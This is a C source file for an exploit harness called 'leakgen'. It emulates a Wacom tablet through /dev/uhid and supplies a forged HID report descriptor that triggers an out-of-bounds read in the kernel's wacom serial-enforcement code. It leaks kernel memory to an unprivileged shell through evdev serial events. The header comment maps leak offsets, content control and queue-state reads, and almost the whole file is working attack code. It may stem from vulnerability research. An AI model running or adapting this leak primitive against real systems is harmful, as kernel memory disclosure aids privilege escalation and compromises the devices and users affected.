/*
 * leakgen - wacom ToolSerialNumber OOB read harness (Path B, leak primitive)
 *
 * Creates a uhid HID device whose descriptor carries a 32-bit
 * ToolSerialNumber field with a forged usage array.  Report Count stays 1,
 * so the report is 5 bytes, but wacom_wac_pen_serial_enforce() iterates
 * field->maxusage and extracts 32 bits per usage index.  With the usage at
 * index j the kernel reads
 *
 *     uhid_device + 88 + 4*j
 *
 * (input_buf@80, input2.size@84, input2.data@86, field report_offset 8 bits,
 * raw_data+1 in the extract call -> data + 2 + 4*j).  A non-zero value is
 * stored in wacom_wac->serial[0] and delivered to the pen evdev node as
 * EV_MSC / MSC_SERIAL, which a shell-domain reader can observe.
 *
 * Content control: the same INPUT2 payload is copied verbatim into
 * uhid->input_buf, so a magic written at data[4*j + 2] is read back exactly
 * (verified at j = 8 / 500 / 1000).
 *
 * Modes:
 *   leakgen <rdesc> <hold_ms>            drain queue, then leak (probe replies
 *                                        are read from the queue)
 *   leakgen <rdesc> <hold_ms> noread     never read the queue; blind-reply
 *                                        GET_REPORT ids 1..16 so probe
 *                                        completes while START and the probe
 *                                        request stay resident in outq[]
 *   leakgen <rdesc> <hold_ms> [noread] [magic] [off]
 *                                        + write magic (32-bit) at data[off]
 *
 * Queue layout is observable through the same primitive: the 4-byte read at
 * uhid+4492 yields head | tail << 8 (j = 1101).
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/input.h>
#include <linux/uhid.h>
#include <poll.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <unistd.h>

#define EXTRACT_BASE 88u   /* uhid offset read for index 0 */

static long long now_ms(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return ts.tv_sec * 1000LL + ts.tv_nsec / 1000000;
}

static int mkdev(const char *rdesc) {
    FILE *f = fopen(rdesc, "rb");
    if (!f) { perror("fopen"); return -1; }
    static struct uhid_event ev;
    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_CREATE2;
    strcpy((char *)ev.u.create2.name, "shell-wacom");
    size_t n = fread(ev.u.create2.rd_data, 1, sizeof(ev.u.create2.rd_data), f);
    if (ferror(f)) { perror("fread"); fclose(f); return -1; }
    fclose(f);
    if (n == 0) { fprintf(stderr, "empty rdesc: %s\n", rdesc); return -1; }
    ev.u.create2.rd_size = n;
    ev.u.create2.bus = 3;          /* BUS_USB so hid-wacom binds */
    ev.u.create2.vendor = 0x056a;  /* Wacom */
    ev.u.create2.product = 0x0001;
    int fd = open("/dev/uhid", O_RDWR | O_CLOEXEC | O_NONBLOCK);
    if (fd < 0) { perror("open uhid"); return -1; }
    if (write(fd, &ev, sizeof(ev)) != (ssize_t)sizeof(ev)) { perror("CREATE2"); close(fd); return -1; }
    printf("CREATE2 rd_size=%zu\n", n);
    return fd;
}

static unsigned long g_magic;
static int g_magic_off = -1;

static int send_input2(int fd) {
    struct uhid_event w;
    memset(&w, 0, sizeof(w));
    w.type = UHID_INPUT2;
    /* Report ID 1 + InRange byte (+ 32-bit serial) = 6 bytes, which is
     * report->size; wacom_raw_event rejects reports > WACOM_PKGLEN_MAX. */
    w.u.input2.size = 6;
    w.u.input2.data[0] = 0x01;  /* report id 1 */
    w.u.input2.data[1] = 0x01;  /* InRange = 1 */
    if (g_magic_off >= 0 && g_magic_off + 4 <= (int)sizeof(w.u.input2.data))
        memcpy(&w.u.input2.data[g_magic_off], &g_magic, 4);
    ssize_t n = write(fd, &w, sizeof(w));
    printf("INPUT2 -> %zd errno=%d\n", n, n < 0 ? errno : 0);
    return n >= 0 ? 0 : -1;
}

int main(int argc, char **argv) {
    if (argc < 3) {
        fprintf(stderr, "usage: %s <rdesc> <hold_ms> [noread] [magic] [off]\n", argv[0]);
        return 2;
    }
    const char *rdesc = argv[1];
    char *end = NULL;
    long hold_l;
    int noread = 0;
    int ai = 3;
    int hold;

    errno = 0;
    hold_l = strtol(argv[2], &end, 10);
    if (errno != 0 || end == argv[2] || *end != 0 ||
        hold_l < 0 || hold_l > 3600000L) {
        fprintf(stderr, "invalid hold_ms (0..3600000)\n");
        return 2;
    }
    hold = (int)hold_l;
    if (ai < argc && strcmp(argv[ai], "noread") == 0) {
        noread = 1;
        ai++;
    }
    if (ai < argc) {
        unsigned long long magic_ull;
        long off;

        if (ai + 1 >= argc) {
            fprintf(stderr, "usage: %s <rdesc> <hold_ms> [noread] [magic] [off]\n",
                    argv[0]);
            return 2;
        }
        end = NULL;
        errno = 0;
        magic_ull = strtoull(argv[ai], &end, 0);
        if (errno != 0 || end == argv[ai] || *end != 0 ||
            magic_ull > 0xffffffffULL) {
            fprintf(stderr, "invalid magic: %s\n", argv[ai]);
            return 2;
        }
        end = NULL;
        errno = 0;
        off = strtol(argv[ai + 1], &end, 10);
        if (errno != 0 || end == argv[ai + 1] || *end != 0 || off < 0 ||
            off > (long)sizeof(((struct uhid_event *)0)->u.input2.data) - 4L) {
            fprintf(stderr, "invalid offset: %s\n", argv[ai + 1]);
            return 2;
        }
        g_magic = (unsigned long)magic_ull;
        g_magic_off = (int)off;
        printf("magic=0x%lx at data[%d]\n", g_magic, g_magic_off);
        ai += 2;
    }
    if (ai != argc) {
        fprintf(stderr, "usage: %s <rdesc> <hold_ms> [noread] [magic] [off]\n",
                argv[0]);
        return 2;
    }
    long long t0 = now_ms();

    int fd = mkdev(rdesc);
    if (fd < 0) return 1;

    int started = 0, drained = 0, sent = 0, ready = 0;
    long long t_ready = 0;
    struct uhid_event r, w;

    int fail = 0;

    if (noread) {
        /* Reply without reading: report ids are a simple incrementing counter,
         * so ids 1..16 cover the probe request.  Queued events stay in outq[]
         * until a read() consumes them. */
        for (int round = 0; round < 8 && !fail; round++) {
            for (unsigned id = 1; id <= 16; id++) {
                memset(&w, 0, sizeof(w));
                w.type = UHID_GET_REPORT_REPLY;
                w.u.get_report_reply.id = id;
                if (write(fd, &w, sizeof(w)) != sizeof(w)) {
                    perror("write blind reply");
                    fail = 1;
                    break;
                }
            }
            usleep(20000);
        }
        if (!fail) {
            printf("blind replies sent (queue kept resident)\n");
            started = 1;
            ready = 1;
            t_ready = now_ms();
        }
    }

    while (!fail && now_ms() - t0 < hold) {
        if (!noread) {
            struct pollfd pfd;
            int pr;

            pfd.fd = fd;
            pfd.events = POLLIN;
            pfd.revents = 0;
            pr = poll(&pfd, 1, 20);
            if (pr < 0) {
                if (errno != EINTR) {
                    perror("poll uhid");
                    fail = 1;
                    break;
                }
            } else if (pr == 0) {
                /* Empty poll window after START: queue is drained. */
                if (started) drained++;
                if (drained >= 2 && !ready) {
                    ready = 1;
                    t_ready = now_ms();
                    printf("queue drained at +%lldms\n", t_ready - t0);
                }
            } else if (pfd.revents & (POLLERR | POLLHUP | POLLNVAL)) {
                fprintf(stderr, "uhid poll error revents=%#x\n",
                        pfd.revents);
                fail = 1;
                break;
            } else if (pfd.revents & POLLIN) {
                int rn = read(fd, &r, sizeof(r));

                if (rn > 0) {
                    drained = 0;
                    if (r.type == UHID_START) {
                        started = 1;
                        printf("START at +%lldms\n", now_ms() - t0);
                    } else if (r.type == UHID_GET_REPORT) {
                        memset(&w, 0, sizeof(w));
                        w.type = UHID_GET_REPORT_REPLY;
                        w.u.get_report_reply.id = r.u.get_report.id;
                        if (write(fd, &w, sizeof(w)) != sizeof(w)) {
                            perror("write get_report_reply");
                            fail = 1;
                            break;
                        }
                    } else if (r.type == UHID_SET_REPORT) {
                        memset(&w, 0, sizeof(w));
                        w.type = UHID_SET_REPORT_REPLY;
                        w.u.set_report_reply.id = r.u.set_report.id;
                        if (write(fd, &w, sizeof(w)) != sizeof(w)) {
                            perror("write set_report_reply");
                            fail = 1;
                            break;
                        }
                    }
                } else if (rn < 0 && errno == EINTR) {
                    /* retry */
                } else if (rn == 0) {
                    fprintf(stderr, "uhid read EOF\n");
                    fail = 1;
                    break;
                } else if (errno == EAGAIN || errno == EWOULDBLOCK) {
                    /* Spurious readiness; EAGAIN is not queue-drained. */
                } else {
                    perror("read uhid");
                    fail = 1;
                    break;
                }
            }
        }
        if (ready && sent < 6) {
            /* Delay the first report so a launcher can open evread first. */
            if (now_ms() - t_ready < 1500 + sent * 200) { usleep(20000); continue; }
            if (send_input2(fd) == 0) sent++;
        }
        usleep(20000);
    }
    memset(&w, 0, sizeof(w));
    w.type = UHID_DESTROY;
    if (write(fd, &w, sizeof(w)) != sizeof(w)) {
        perror("write destroy");
        fail = 1;
    }
    close(fd);
    printf("DONE\n");
    return fail ? 1 : 0;
}
